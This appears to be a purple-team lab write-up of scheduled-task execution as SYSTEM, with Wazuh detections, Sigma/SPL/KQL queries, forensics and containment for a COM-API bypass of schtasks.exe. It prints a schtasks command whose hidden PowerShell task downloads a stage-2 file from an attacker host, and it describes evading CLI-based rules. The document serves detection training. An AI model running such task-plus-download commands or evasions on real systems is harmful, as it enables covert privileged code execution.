# AGC-017 — Task-Triggered Suspicious Execution (`schtasks.exe` + COM API Bypass, `SYSTEM` Context & `EID 106` Hardening)

<p align="center">
  <img alt="Category" src="https://img.shields.io/badge/Category-02--Execution-0F766E?style=for-the-badge&labelColor=0B1220">
  <img alt="MITRE" src="https://img.shields.io/badge/MITRE-T1053.005%20%C2%B7%20T1059.001%20%C2%B7%20T1059.003%20%C2%B7%20T1105-red?style=for-the-badge&labelColor=0B1220">
  <img alt="Verdict" src="https://img.shields.io/badge/Verdict-True%20Positive-critical?style=for-the-badge&labelColor=0B1220">
  <img alt="Confidence" src="https://img.shields.io/badge/Confidence-Critical-red?style=for-the-badge&labelColor=0B1220">
  <img alt="Methodology" src="https://img.shields.io/badge/Purple%20Team-Red%20%2B%20Blue%20Live-success?style=for-the-badge&labelColor=0B1220">
</p>

> **Role Attribution & Engineering Transparency:**  
> * **Live Red+Blue Execution, SIEM Triage & Incident Investigation:** Executed end-to-end by **Ali Hayder Fawzi (TOOSHY2)** acting as **SOC Tier-1 / Tier-2 Analyst**.  
> * **Tier-3 SIEM Infrastructure & Defensive Scripting Assistance:** The custom **Wazuh SOC Operations Dashboard** ([`docs/05-wazuh-soc-dashboard-and-rules.md`](../../../docs/05-wazuh-soc-dashboard-and-rules.md)), Wazuh agent EventChannel forwarding (`Microsoft-Windows-TaskScheduler/Operational`), Tier-3 rules (`100117`, `100127`), and Blue Team automation helpers ([`Investigate-ScheduledTask.ps1`](tools/Investigate-ScheduledTask.ps1), [`Contain-AGC017.ps1`](tools/Contain-AGC017.ps1), and [`agc017-scheduled-task-execution.yml`](detections/agc017-scheduled-task-execution.yml)) were developed with **AI engineering assistance acting in a SOC Tier-3 / Detection Engineering role** under Ali's architectural direction, live testing, and review.

---

## 1. Executive Incident Brief & Case Metadata

| Case Attribute | Specification / Verified Value |
|:---|:---|
| **Incident ID** | `AGC-017` (`T100-017` — **Category `02-execution`, Case 7 of 8**) |
| **Primary Technique** | `T1053.005` (Scheduled Task/Job: Scheduled Task — Execution & `SYSTEM` Privilege Escalation) |
| **Supporting Techniques** | `T1059.001` (PowerShell) · `T1059.003` (Windows Command Shell) · `T1105` (Ingress Tool Transfer) · `T1071.001` (HTTP) |
| **Pyramid of Pain Level** | **Level 6 — TTPs (Tough!)** — Native OS TaskScheduler `EID 106` detection defeating `schtasks.exe` CLI evasion via PowerShell COM API |
| **Investigating Analyst** | **Ali Hayder Fawzi (TOOSHY2)** |
| **Execution Window** | `2026-12-13` — `15:22` to `15:46 UTC` |
| **Target Endpoint** | `COMPROMISED-HOST-01` / `COMPROMISED-01` (`10.10.10.103` — `ASHFORDGROVE\Administrator` ➔ **`NT AUTHORITY\SYSTEM`**, Wazuh Agent `004`) |
| **Adversary Host (Red)** | `EXT-ATTACKER-SIM` (`10.10.40.10:80` — hosting `/agc017-stage2.txt`) |
| **SIEM & Custom Rules** | `WAZUH-SIEM-01` (`10.10.30.10`) — Rules **`100117` (Lvl 10 `schtasks /create`)** & **`100127` (Lvl 12 `TaskScheduler EID 106` COM Bypass Catcher)** |
| **Triage Verdict** | **True Positive (Confirmed Dual-Vector `SYSTEM` Task Execution, COM API Bypass Caught Live & Pre-Deletion XML Preservation)** |
| **Triage Confidence** | **Critical** (`100%` precision — `0` FP on `schtasks.exe /query` control, full 4-event TaskScheduler lifecycle `EID 106/110/200/201`, both Wazuh rules fired live, and Kali Stage-2 ingress confirmed) |
| **MITRE Navigator Layer** | [`AGC-017.json`](../../../MITRE-Mapping/layers/AGC-017.json) |
| **Kill-Chain Context** | ◀ [`AGC-016`](../AGC-016-wmi-process-creation/README.md) (WMI Process Creation) · ▶ [`AGC-018`](../AGC-018-eicar-detection-test/README.md) (EICAR Pipeline Validation) · Persistence Twin: [`AGC-020`](../../03-persistence/AGC-020-scheduled-task/README.md) |

### Executive Summary
Most entry-level SIEM rules monitor Scheduled Task abuse solely by alerting on **`schtasks.exe /create`** in Sysmon Event ID 1. Adversaries routinely defeat that detection in one line by invoking PowerShell's **`Register-ScheduledTask`** cmdlet — which calls the Windows Task Scheduler **COM API** directly without ever launching `schtasks.exe`. Worse still, Windows Security Event ID **`4698`** (*A scheduled task was created*) is disabled by default (`Other Object Access Events: No Auditing`).

In Scenario **AGC-017**, we executed a full three-path Purple Team test against `COMPROMISED-HOST-01` using **`NT AUTHORITY\SYSTEM`** execution contexts and proved end-to-end detection across both vectors:

1. **Benign Precision Control (`0 False Positives`):** Ran `schtasks.exe /query /fo TABLE` — verified **zero alerts** from Rules `100117` and `100127`.
2. **Vector A — Classic `schtasks.exe /create` + `/run` as `SYSTEM` (`\AGC017_ExecTask`):** `schtasks.exe` (`PID 8296`, `15:22:55Z`, Wazuh Doc `Jz70b6IBQNVPGHOHcc8A`) created `\AGC017_ExecTask` with `/ru SYSTEM /rl HIGHEST` and triggered it immediately (`PID 11236`). `svchost.exe` (`Schedule`) spawned hidden **`powershell.exe` (`PID 5300`) as `NT AUTHORITY\SYSTEM`**, which pulled `http://10.10.40.10/agc017-stage2.txt` from Kali (`WindowsPowerShell/5.1.26100.9818`) and wrote `AGC-017-schtask-stage2-verified` to `C:\Windows\Temp\agc017.txt`. Caught by **BOTH Rule `100117` (Level 10)** AND **Rule `100127` (Level 12)**.
3. **Vector B — `schtasks.exe` Bypass via PowerShell `Register-ScheduledTask` COM API (`\AGC017_COM_Bypass`):** Registered and launched `\AGC017_COM_Bypass` as `NT AUTHORITY\SYSTEM` with **ZERO `schtasks.exe` execution**! As expected, CLI-only Rule `100117` never fired — proving the bypass — while **`svchost.exe` spawned `cmd.exe` (`PID 2528`, `15:22:59Z`) as `SYSTEM`**, appending `AGC-017-com-api-bypass-verified`. Our **Tier-3 Hardening Rule `100127` (Level 12, Wazuh Doc `Kj70b6IBQNVPGHOHjM9Y`)** monitoring forwarded **`Microsoft-Windows-TaskScheduler/Operational` Event ID `106`** caught **`\AGC017_COM_Bypass`** immediately!
4. **Forensic Gap Audits & Pre-Deletion XML Preservation:**
   - **`Investigate-ScheduledTask.ps1`** reconstructed the full 4-event TaskScheduler lifecycle (**`EID 106 ➔ 110 ➔ 200 ➔ 201`**) for both tasks, flagged both undocumented `RunAs: SYSTEM` definitions, and exposed **two live visibility gaps**: (1) Windows Security **`EID 4698` is `No Auditing`** (`Other Object Access Events`), and (2) `SYSTEM`-context `powershell.exe` egress (`PID 5300`) was omitted by the endpoint Sysmon EID 3 filter (proving why perimeter/server logs are essential!).
   - **`Contain-AGC017.ps1`** followed DFIR chain-of-custody discipline: **exported the complete XML definitions** of `\AGC017_ExecTask` (`1,336` bytes) and `\AGC017_COM_Bypass` (`1,089` bytes) with **SHA-256 digests** *before* unregistering both tasks (`Remaining AGC017 tasks: 0`) and quarantining `agc017.txt`.

---

## 2. Three-Vector Scheduled Task Matrix & Decoupled Execution Graph

### Three-Vector Task-Triggered Execution Test Matrix

| Test Vector | Creation Mechanism (`UTC`) | `schtasks.exe` Spawned? | `svchost.exe` Child & Context | Wazuh Detection Result |
|:---|:---|:---:|:---|:---|
| **0. Control (`0 FP`)** | `schtasks.exe /query /fo TABLE` | Yes (read-only) | None | **None (`0 FP`)** — Verified Precision |
| **A. Classic `schtasks.exe`** | `schtasks.exe /create /tn AGC017_ExecTask ... /ru SYSTEM /rl HIGHEST /f` (`PID 8296`, `15:22:55Z`) | **Yes** (`8296` + `11236`) | `svchost.exe` ➔ **`powershell.exe (PID 5300)`** (`NT AUTHORITY\SYSTEM`) ➔ Kali `/agc017-stage2.txt` | **`100117` (Lvl 10, Doc `Jz70b6...`)** + **`100127` (Lvl 12, EID 106)** |
| **B. COM API Bypass** | `Register-ScheduledTask -TaskName AGC017_COM_Bypass -UserId SYSTEM` (`15:22:59Z`) | **NO (`0` CLI hits!)** | `svchost.exe` ➔ **`cmd.exe (PID 2528)`** (`NT AUTHORITY\SYSTEM`) ➔ `agc017.txt` | **`100117`: BYPASSED** · **`100127` (Lvl 12, Doc `Kj70b6...`): CAUGHT!** |

### End-to-End Task Scheduler Decoupling & COM Bypass Detection Graph

```mermaid
flowchart TB
    PS0["Elevated Admin Shell<br/>powershell.exe · PID 7948<br/>ASHFORDGROVE\Administrator"]
    VA["Vector A: schtasks.exe (PID 8296 / 11236)<br/>/create /tn AGC017_ExecTask /ru SYSTEM /rl HIGHEST<br/>Wazuh Rule 100117 (Lvl 10 · Doc Jz70b6...)"]
    VB["Vector B: Register-ScheduledTask (COM API)<br/>TaskName: \AGC017_COM_Bypass (ZERO schtasks.exe!)<br/>Bypasses Rule 100117"]
    TS["Windows Task Scheduler Service<br/>svchost.exe (-k netsvcs -p -s Schedule)<br/>TaskScheduler/Operational EID 106 -> 110 -> 200 -> 201<br/>Wazuh Rule 100127 (Lvl 12 · Catches BOTH!)"]
    CH1["SYSTEM Child A · powershell.exe (PID 5300)<br/>NT AUTHORITY\SYSTEM · -WindowStyle Hidden<br/>Pulls /agc017-stage2.txt -> agc017.txt"]
    CH2["SYSTEM Child B · cmd.exe (PID 2528)<br/>NT AUTHORITY\SYSTEM · 15:22:59Z<br/>Appends AGC-017-com-api-bypass-verified"]
    KALI["EXT-ATTACKER-SIM · 10.10.40.10:80<br/>15:28:15Z · GET /agc017-stage2.txt<br/>UA: WindowsPowerShell/5.1.26100.9818"]

    PS0 -->|"CLI Creation"| VA
    PS0 -->|"Direct COM RPC"| VB
    VA -->|"EID 106 (S-1-5-18)"| TS
    VB -->|"EID 106 (Doc Kj70b6...)"| TS
    TS -->|"Instance {c2f2f31b...}"| CH1
    TS -->|"Instance {75612326...}"| CH2
    CH1 -->|"HTTP TCP/80"| KALI

    classDef parent fill:#0B1F2A,stroke:#2DD4BF,color:#CCFBF1
    classDef crit fill:#3B0D18,stroke:#F43F5E,color:#FFE4E6
    classDef svc fill:#1E1B4B,stroke:#818CF8,color:#E0E7FF
    classDef net fill:#2A1D0B,stroke:#F59E0B,color:#FEF3C7
    class PS0 parent
    class VA,VB,CH1,CH2 crit
    class TS svc
    class KALI net
```

---

## 3. Hands-On Execution & Forensic Evidence (10 Live Captures)

### Step 1: Adversary Stage-2 Payload Verified (`EXT-ATTACKER-SIM`)
On `EXT-ATTACKER-SIM` (`10.10.40.10`), `/opt/attacker/www/agc017-stage2.txt` (`SHA-256: 641c1822544a97cd3d273302699c6bdb63a5c36b449e43a150ed21d894e0e23e`) was verified live over `attacker-http.service` (`active`):

![Kali Stage-2 Payload Readiness for AGC-017](screenshots/AGC-017-1.png)
*Figure 1: `EXT-ATTACKER-SIM` (`10.10.40.10`) verifying `/agc017-stage2.txt` (`AGC-017-schtask-stage2-verified`) and `attacker-http.service` status `active`.*

---

### Step 2: Three-Vector `SYSTEM` Task Execution & Kali Stage-2 Log
On `COMPROMISED-HOST-01`, the read-only `schtasks.exe /query /fo TABLE` control executed first, followed by Vector A (`schtasks.exe /create /tn "AGC017_ExecTask" ... /ru SYSTEM /rl HIGHEST /f` + `/run`) and Vector B (`Register-ScheduledTask -TaskName "AGC017_COM_Bypass"` with `-UserId "SYSTEM"`). Reading `C:\Windows\Temp\agc017.txt` confirmed both `SYSTEM`-context tasks succeeded:

![Three-Vector Scheduled Task Execution on Victim Endpoint](screenshots/AGC-017-2.png)
*Figure 2: Elevated PowerShell on `COMPROMISED-HOST-01` executing the benign query control, Vector A (`AGC017_ExecTask`), and Vector B (`AGC017_COM_Bypass`), verifying both output lines (`AGC-017-schtask-stage2-verified` and `AGC-017-com-api-bypass-verified`) in `C:\Windows\Temp\agc017.txt`.*

On `EXT-ATTACKER-SIM`, `/opt/attacker/logs/http.log` confirmed the `SYSTEM`-context hidden PowerShell task (`PID 5300`) downloaded `/agc017-stage2.txt` bearing `WindowsPowerShell/5.1.26100.9818`:

![Kali HTTP Sink Log Showing Task-Triggered Stage-2 Pull](screenshots/AGC-017-3.png)
*Figure 3: `EXT-ATTACKER-SIM` (`tail -n 10 /opt/attacker/logs/http.log`) recording `2026-12-13T15:28:15Z GET http src=10.10.10.103 path=/agc017-stage2.txt host=10.10.40.10 ua=Mozilla/5.0 ... WindowsPowerShell/5.1.26100.9818`.*

---

### Step 3: Live Wazuh Tier-1 Dashboard Surge (Dual Rules `100117` + `100127`)
Refreshing **Ashford Grove SOC — Tier-1 Execution & Alert Triage Operations** (`Last 1 hour`) displayed **`4` Actionable Alerts**, **`3` High / Critical Alerts**, and **`3` Custom Tier-3 Rules** isolated to `COMPROMISED-01` — surfacing **Rule `100127` (Level 12 — `EID 106` for both tasks)** alongside **Rule `100117` (Level 10 — `schtasks /create`)**, mapped to **`T1053.005`** & **`T1105`** with **`0` false positives** on `schtasks /query`:

![Wazuh Tier-1 Operations Dashboard Showing Rules 100127 and 100117](screenshots/AGC-017-4.png)
*Figure 4: Wazuh Tier-1 Operations Dashboard showing `4` Actionable Alerts, `3` High/Critical Custom AGC Rules (`100127` Lvl 12 & `100117` Lvl 10), MITRE donut (`T1053.005`, `T1105`), and `100%` endpoint isolation to `COMPROMISED-01`.*

---

### Step 4: Deep-Dive SIEM Triage — Rule `100117` (Level 10 `schtasks.exe /create`)
Inspecting Wazuh Discover document **`Jz70b6IBQNVPGHOHcc8A`** (`wazuh-alerts-4.x-2026.12.13`, Alert ID `1797174619.7085371`) captured Vector A's full `schtasks.exe` CLI creation parameters including `/ru SYSTEM /rl HIGHEST` and the Kali Stage-2 URL:

| Wazuh / Sysmon Field | Verified Forensic Value |
|:---|:---|
| **Document ID / Alert ID** | `Jz70b6IBQNVPGHOHcc8A` · `1797174619.7085371` (`wazuh-alerts-4.x-2026.12.13`) |
| **Rule ID / Severity** | **`100117`** · **Level `10` (High)** · `firedtimes: 1` |
| **MITRE Mapping** | **`T1053.005`** (`Scheduled Task` — `Execution, Persistence, Privilege Escalation`) |
| **Process / Parent** | `C:\Windows\System32\schtasks.exe` (`PID: 8296`, `ParentPID: 7948 powershell.exe`) |
| **Binary Hash (SHA-256)** | `020F91505129B8CCB2375D9967503C6F05C1C800F7094A7B7F74D37C9D5C185E` (`10.0.26100.9974`) |
| **CommandLine** | `"C:\WINDOWS\system32\schtasks.exe" /create /tn AGC017_ExecTask /tr "powershell.exe -NoProfile -WindowStyle Hidden -Command (Invoke-WebRequest -Uri http://10.10.40.10/agc017-stage2.txt -UseBasicParsing).Content.Trim() \| Out-File C:\Windows\Temp\agc017.txt -Encoding ascii" /sc once /st 00:00 /ru SYSTEM /rl HIGHEST /f` |
| **User / Event UTC** | `ASHFORDGROVE\Administrator` (`IntegrityLevel: High`) · `2026-12-13 15:22:55.408 UTC` (`EventRecordID: 53150`) |

![Wazuh Discover Sysmon Fields for Rule 100117](screenshots/AGC-017-5.png)
*Figure 5: Upper section of Discover document `Jz70b6IBQNVPGHOHcc8A` capturing `schtasks.exe` (`PID 8296`, `agent.id: 004`) creating `\AGC017_ExecTask` with `/ru SYSTEM /rl HIGHEST` and the remote Kali payload URL.*

![Wazuh Discover Rule 100117 Level 10 Metadata](screenshots/AGC-017-6.png)
*Figure 6: Lower section of Discover document `Jz70b6IBQNVPGHOHcc8A` confirming `rule.id: 100117`, `rule.level: 10`, `EventRecordID: 53150`, and MITRE tag `T1053.005` (`Execution, Persistence, Privilege Escalation`).*

---

### Step 5: Deep-Dive SIEM Triage — Rule `100127` (Level 12 Catching COM API Bypass `\AGC017_COM_Bypass`!)
Inspecting Wazuh Discover document **`Kj70b6IBQNVPGHOHjM9Y`** (`wazuh-alerts-4.x-2026.12.13`, Alert ID `1797174623.7102079`) delivered the centerpiece proof of `AGC-017`: even though **`schtasks.exe` never executed** for Vector B, our forwarded **`Microsoft-Windows-TaskScheduler/Operational`** channel caught **`Event ID 106`** and fired **Tier-3 Rule `100127` (Level 12)**:

| Wazuh / TaskScheduler Field | Verified Forensic Value |
|:---|:---|
| **Document ID / Alert ID** | `Kj70b6IBQNVPGHOHjM9Y` · `1797174623.7102079` (`wazuh-alerts-4.x-2026.12.13`) |
| **Rule ID / Severity** | **`100127`** · **Level `12` (Critical)** · `firedtimes: 2` |
| **Windows Channel / EID** | `Microsoft-Windows-TaskScheduler/Operational` · **Event ID `106`** (`EventRecordID: 23490`) |
| **Provider / Service PID** | `Microsoft-Windows-TaskScheduler` (`{de7b24ea-73c8-4a09-985d-5bdadcfa9017}`, `svchost PID: 2176`, `ThreadID: 11168`) |
| **Registered Task / Actor** | **`\AGC017_COM_Bypass`** · `userContext: ASHFORDGROVE\Administrator` |
| **System Timestamp (UTC)** | `2026-12-13T15:22:59.6004583Z` |
| **MITRE Mapping** | **`T1053.005`** (`Scheduled Task` — `Execution, Persistence, Privilege Escalation`) |

![Wazuh Discover TaskScheduler EID 106 Fields for Rule 100127](screenshots/AGC-017-7.png)
*Figure 7: Upper section of Discover document `Kj70b6IBQNVPGHOHjM9Y` showing `Microsoft-Windows-TaskScheduler/Operational` `Event ID 106` recording `User "ASHFORDGROVE\Administrator" registered Task Scheduler task "\AGC017_COM_Bypass"`.*

![Wazuh Discover Rule 100127 Level 12 Metadata](screenshots/AGC-017-8.png)
*Figure 8: Lower section of Discover document `Kj70b6IBQNVPGHOHjM9Y` confirming `rule.id: 100127`, `rule.level: 12`, `firedtimes: 2`, and automatic `T1053.005` attribution for the COM API bypass.*

---

### Step 6: Automated Task Forensics, Full Lifecycle Reconstruction & Live Visibility-Gap Audit
Executing **[`Investigate-ScheduledTask.ps1`](tools/Investigate-ScheduledTask.ps1)** (`15:42:49 UTC`) exported `C:\SOC-Tools\AGC-017\agc017-forensic-timeline.json` and produced five decisive forensic findings:

1. **`[1/5]` Decoupled `svchost.exe` Children (`NT AUTHORITY\SYSTEM`):** Reconstructed `svchost.exe ➔ powershell.exe (PID 5300)` (`15:22:55Z`) and `svchost.exe ➔ cmd.exe (PID 2528)` (`15:22:59Z`) — proving `AGC017_COM_Bypass` produced **zero** `schtasks.exe` entries!
2. **`[2/5]` Complete 4-Event TaskScheduler Lifecycle (`EID 106 ➔ 110 ➔ 200 ➔ 201`):**
   - `\AGC017_ExecTask` (Instance `{c2f2f31b-a5bf-42ba-943a-a79fa1aa2cd2}`): `106` (`15:22:55Z`, `S-1-5-18`) ➔ `110` (`System`) ➔ `200` (`powershell.exe`) ➔ `201` (`15:22:56Z`, completed).
   - `\AGC017_COM_Bypass` (Instance `{75612326-a831-4c69-a703-90b17e94df1b}`): `106` (`15:22:59Z`, `ASHFORDGROVE\Administrator`) ➔ `110` (`System`) ➔ `200` (`cmd.exe`) ➔ `201` (`15:22:59Z`, completed).
3. **`[3/5]` Baseline Diff:** Flagged both undocumented root-path (`\`) tasks running as `SYSTEM`.
4. **`[4/5]` Honest Telemetry-Gap Observation (Sysmon EID 3 under `SYSTEM`):** `[4/5]` returned `[-] No recent EID 3 connections to 10.10.40.10` because the endpoint SwiftOnSecurity Sysmon config excluded `SYSTEM`-context `powershell.exe` (`PID 5300`) from EID 3 logging — proving why **defense-in-depth correlation** with perimeter/server HTTP logs (`Figure 3`) is mandatory!
5. **`[5/5]` Live Security Audit Policy Gap (`EID 4698`):** Confirmed **`Other Object Access Events: No Auditing`** — proving Windows Security `EID 4698` is currently blind and validating why forwarding `TaskScheduler/Operational EID 106` (`Rule 100127`) was mission-critical.

![Investigate-ScheduledTask Full Lifecycle and Audit Policy Gap](screenshots/AGC-017-9.png)
*Figure 9: `Investigate-ScheduledTask.ps1` (`15:42:49 UTC`) reconstructing `svchost.exe -> powershell/cmd` (`SYSTEM`), full `EID 106/110/200/201` lifecycles, undocumented task baseline diff, and live `auditpol` proof of the `EID 4698` (`No Auditing`) gap.*

---

### Step 7: Pre-Deletion XML Preservation, Task Eradication & SHA-256 Quarantine
Executing **[`Contain-AGC017.ps1`](tools/Contain-AGC017.ps1)** (`15:46:01`–`15:46:03 UTC`) preserved full XML definitions of both tasks with SHA-256 hashes *prior* to removal (recorded in Wazuh as TaskScheduler `EID 141` / `142` deletions), quarantined `C:\Windows\Temp\agc017.txt`, and confirmed `Remaining AGC017 tasks: 0` & `Temp marker path clean: True`:

![Contain-AGC017 XML Preservation, Task Removal, and SHA-256 Quarantine](screenshots/AGC-017-10.png)
*Figure 10: `Contain-AGC017.ps1` (`15:46:01 UTC`) exporting XML definitions for `\AGC017_ExecTask` and `\AGC017_COM_Bypass` with SHA-256 hashes before removal, quarantining `agc017.txt`, verifying `Remaining AGC017 tasks: 0`, and displaying the `auditpol` `EID 4698` remediation command.*

---

## 4. Detection Engineering Insight: Tuning `Rule 100127` for Enterprise Baseline Noise

Auditing `alerts.json` on `WAZUH-SIEM-01` across the full day also revealed an authentic **production false-positive tuning insight** for Rule `100127`:
- Legitimate Windows/Microsoft software installers periodically register tasks outside `\Microsoft\` (e.g., `\OneDrive Standalone Update Task-S-1-5-21-...`) and Group Policy refreshes under `\Microsoft\Windows\GroupPolicy\{GUID}` (where double-escaped backslashes in Windows EventChannel JSON require matching `^\\\\Microsoft\\\\` in PCRE2!).
- **Production Tuning Action:** Tighten `Rule 100127`'s exclusion regex to `^(?i)(\\{1,2}Microsoft\\|\\{1,2}OneDrive Standalone Update Task)` and correlate `EID 106` with `EID 200` (`ActionName` matching `powershell.exe`, `cmd.exe`, `mshta.exe`, `wscript.exe`, or user-writable paths `\Temp\`, `\Users\Public\`) to maintain **zero alert fatigue** across thousands of endpoints.

---

## 5. Multi-SIEM Portable Detection Engineering

### 5.1 Portable Sigma Rule (YAML)
Stored at [`detections/agc017-scheduled-task-execution.yml`](detections/agc017-scheduled-task-execution.yml) — covers `schtasks.exe /create` with script/URL actions and pairs with `TaskScheduler/Operational EID 106` and `Security EID 4698` to catch COM API bypasses.

### 5.2 Splunk SPL (Unified CLI + `EID 106` + `EID 4698` Coverage)
```spl
(index=sysmon EventCode=1 Image="*\\schtasks.exe" CommandLine="*/create*")
OR (index=wineventlog source="Microsoft-Windows-TaskScheduler/Operational" EventCode=106 NOT TaskName="\\Microsoft\\*")
OR (index=wineventlog EventCode=4698 NOT TaskName="\\Microsoft\\*")
| table _time host User EventCode TaskName CommandLine
| sort - _time
```

### 5.3 Microsoft Sentinel / Defender for Endpoint (KQL)
```kql
union
  (DeviceProcessEvents
   | where Timestamp > ago(24h) and FileName =~ "schtasks.exe" and ProcessCommandLine has "/create"
   | project Timestamp, DeviceName, AccountName, Detail=ProcessCommandLine, Source="MDE_Process"),
  (SecurityEvent
   | where TimeGenerated > ago(24h) and EventID == 4698 and TaskName !startswith "\\Microsoft\\"
   | project Timestamp=TimeGenerated, DeviceName=Computer, AccountName=Account, Detail=TaskName, Source="WinSecurity_4698")
| order by Timestamp desc
```

---

## 6. NIST SP 800-61r2 Incident Response & Enterprise Hardening

```
            PHASE 1: DETECTION & ANALYSIS (T0 - 5m)
                               |
     +-------------------------+-------------------------+
     |                                                   |
Dual-Vector SIEM Triage                          Lifecycle & Gap Audit
- Triage Rule 100117 (Lvl 10 schtasks)           - Run Investigate-ScheduledTask.ps1.
  & Rule 100127 (Lvl 12 EID 106 COM).            - Correlate EID 106->110->200->201.
- Confirm 0 FP on schtasks /query.               - Audit EID 4698 & SYSTEM EID 3 gap.
     |                                                   |
     +-------------------------+-------------------------+
                               |
            PHASE 2: CONTAINMENT & ERADICATION (T5m - 15m)
                               |
     +-------------------------+-------------------------+
     |                                                   |
DFIR XML Preservation & Removal                  Network & Fleet Hunt
- Run Contain-AGC017.ps1:                        - Block 10.10.40.10:80 on OPNsense.
  * Export XML + SHA-256 BEFORE delete.          - Hunt fleet for non-\Microsoft\
  * Unregister both SYSTEM tasks (0 left).         SYSTEM tasks & EID 106 anomalies.
  * Quarantine agc017.txt w/ SHA-256.
     |                                                   |
     +-------------------------+-------------------------+
                               |
            PHASE 3: RECOVERY & PREVENTION HARDENING
                               |
     +-------------------------+-------------------------+
     |                                                   |
Audit Policy & Sysmon Hardening                  Rule 100127 Noise Tuning
- Enable Security EID 4698 via GPO:              - Update PCRE2 regex for double-slash
  auditpol /set /subcategory:"Other                \\Microsoft\\ & OneDrive updaters.
  Object Access Events" /success:enable          - Include SYSTEM powershell in EID 3.
```

> **Lab Continuity Note:** Both malicious `AGC-017` tasks and `C:\Windows\Temp\agc017.txt` were eradicated cleanly (`Remaining AGC017 tasks: 0`), while `auditpol` and firewall settings remain at baseline for `AGC-018` (EICAR Pipeline Validation) and `AGC-020` (Scheduled-Task Persistence).

---

## 7. SOC L1 ➔ Tier 2 Escalation Ticket

```ini
[TICKET HANDOVER: TIER 1 -> TIER 2]
Ticket ID       : INC-AGC-017
Severity / Pri  : CRITICAL (P1 - SYSTEM Task + COM Bypass)
Triage Verdict  : True Positive (T1053.005 + T1059.001/.003)
Assigned Analyst: Ali (TOOSHY2) | Shift UTC: 2026-12-13
Affected Host   : COMPROMISED-01 (10.10.10.103) -> SYSTEM
Adversary Infra : EXT-ATTACKER-SIM (10.10.40.10:80)

[INCIDENT SUMMARY]
Two unauthorized SYSTEM-level scheduled tasks executed on
COMPROMISED-01: \AGC017_ExecTask (schtasks /create, PID 8296)
pulled /agc017-stage2.txt via hidden PowerShell (PID 5300),
while \AGC017_COM_Bypass used PowerShell Register-ScheduledTask
(COM API) to bypass schtasks.exe and run cmd.exe (PID 2528).

[TRIAGE & FORENSIC EVIDENCE]
• Wazuh Alerts  : Rules 100117 (Lvl 10) & 100127 (Lvl 12).
• COM Bypass    : Rule 100127 (EID 106) caught COM task.
• Task Lifecycle: EID 106 -> 110 -> 200 -> 201 verified x2.
• Kali Log      : 15:28:15Z GET /agc017-stage2.txt (PS 5.1).
• Gaps Audited  : Security EID 4698 No Auditing; Sysmon EID 3.
• Containment   : XMLs + agc017.txt SHA-256 saved; 0 left.

[ACTION ITEMS FOR TIER 2]
[ ] Block 10.10.40.10:80 at OPNsense perimeter firewall.
[ ] Enable Security EID 4698 via GPO (Other Object Access).
[ ] Hunt domain hosts for undocumented RunAs SYSTEM tasks.
[ ] Update Sysmon config to log SYSTEM powershell EID 3 egress.
[ ] Tune Rule 100127 regex for \\Microsoft\\ & OneDrive noise.
```

---

## 8. MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Verified Evidence & Observation | Verdict / Confidence |
|:---|:---|:---|:---|:---|
| **Execution (`TA0002`)** | `T1053.005` | Scheduled Task/Job: Scheduled Task | `\AGC017_ExecTask` created via `schtasks.exe` (`PID 8296`, Wazuh `100117` Lvl 10) and `\AGC017_COM_Bypass` created via PowerShell COM API (`Register-ScheduledTask`, caught by Wazuh `100127` Lvl 12 `EID 106`); full `106/110/200/201` lifecycle confirmed under `NT AUTHORITY\SYSTEM`. | **True Positive / Critical** |
| **Execution (`TA0002`)** | `T1059.001` | PowerShell | `svchost.exe` spawned `powershell.exe -WindowStyle Hidden` (`PID 5300`) as `NT AUTHORITY\SYSTEM` to pull Stage-2 from Kali (`WindowsPowerShell/5.1.26100.9818`). | **True Positive / Critical** |
| **Execution (`TA0002`)** | `T1059.003` | Windows Command Shell | `svchost.exe` spawned `cmd.exe` (`PID 2528`) as `NT AUTHORITY\SYSTEM` from `\AGC017_COM_Bypass`, appending `AGC-017-com-api-bypass-verified`. | **True Positive / Critical** |
| **Command & Control (`TA0011`)** | `T1105` | Ingress Tool Transfer | `SYSTEM`-context hidden PowerShell downloaded `http://10.10.40.10/agc017-stage2.txt` (`SHA-256: 641c1822...894e0e23e`). | **True Positive / Critical** |
| **Command & Control (`TA0011`)** | `T1071.001` | Application Layer: Web Protocols | Kali `/opt/attacker/logs/http.log` confirmed `GET /agc017-stage2.txt` from `10.10.10.103` at `15:28:15Z`. | **True Positive / High** |

---

## 9. Artifact & SHA-256 Chain of Custody

| Artifact / Binary | Path / Quarantine Location | SHA-256 Digest / Purpose |
|:---|:---|:---|
| `AGC017_ExecTask.xml` (Preserved Pre-Deletion) | `C:\SOC-Quarantine\AGC-017\AGC017_ExecTask.xml.quarantined` (`1,336` B) | `6425B47BD4A0095D6DF4927E2A906856A1B7654B8EBF87647AACAAB85148C3A9` |
| `AGC017_COM_Bypass.xml` (Preserved Pre-Deletion) | `C:\SOC-Quarantine\AGC-017\AGC017_COM_Bypass.xml.quarantined` (`1,089` B) | `38C569980ED4E26F5D5EE2C5D92F5A75CCC1A4764B281E372A69A8B977ABC0ED` |
| `agc017.txt` (Quarantined) | `C:\SOC-Quarantine\AGC-017\agc017.txt.quarantined` (`67` B) | `133476719064C38C63CAFDFD3FD85DE20EB92D5C8268BF7BD4B361CA263D7F58` |
| `agc017-stage2.txt` (Kali Red Payload) | `EXT-ATTACKER-SIM:/opt/attacker/www/agc017-stage2.txt` | `641C1822544A97CD3D273302699C6BDB63A5C36B449E43A150ED21D894E0E23E` |
| `schtasks.exe` (Abused OS Utility) | `C:\Windows\System32\schtasks.exe` (`10.0.26100.9974`) | `020F91505129B8CCB2375D9967503C6F05C1C800F7094A7B7F74D37C9D5C185E` |
| `agc017-forensic-timeline.json` | `COMPROMISED-01:C:\SOC-Tools\AGC-017\` (`6,950` B) | Structured JSON timeline (`SchtasksEvents`, `TaskEngineChildren`, `TaskSchedulerLogs`, `AuditEID4698Status`) |
| `quarantine-manifest.json` | `COMPROMISED-01:C:\SOC-Quarantine\AGC-017\` (`919` B) | SHA-256 chain-of-custody manifest (`2026-12-13T15:46:02Z`–`03Z`) |
| [`Investigate-ScheduledTask.ps1`](tools/Investigate-ScheduledTask.ps1) | `COMPROMISED-01:C:\SOC-Tools\AGC-017\` & Repo `tools/` | Blue Team `schtasks`/`svchost` correlator, `EID 106/110/200/201` parser & `auditpol` `EID 4698` auditor |
| [`Contain-AGC017.ps1`](tools/Contain-AGC017.ps1) | `COMPROMISED-01:C:\SOC-Tools\AGC-017\` & Repo `tools/` | Blue Team pre-deletion XML exporter, task eradicator & SHA-256 quarantine utility |
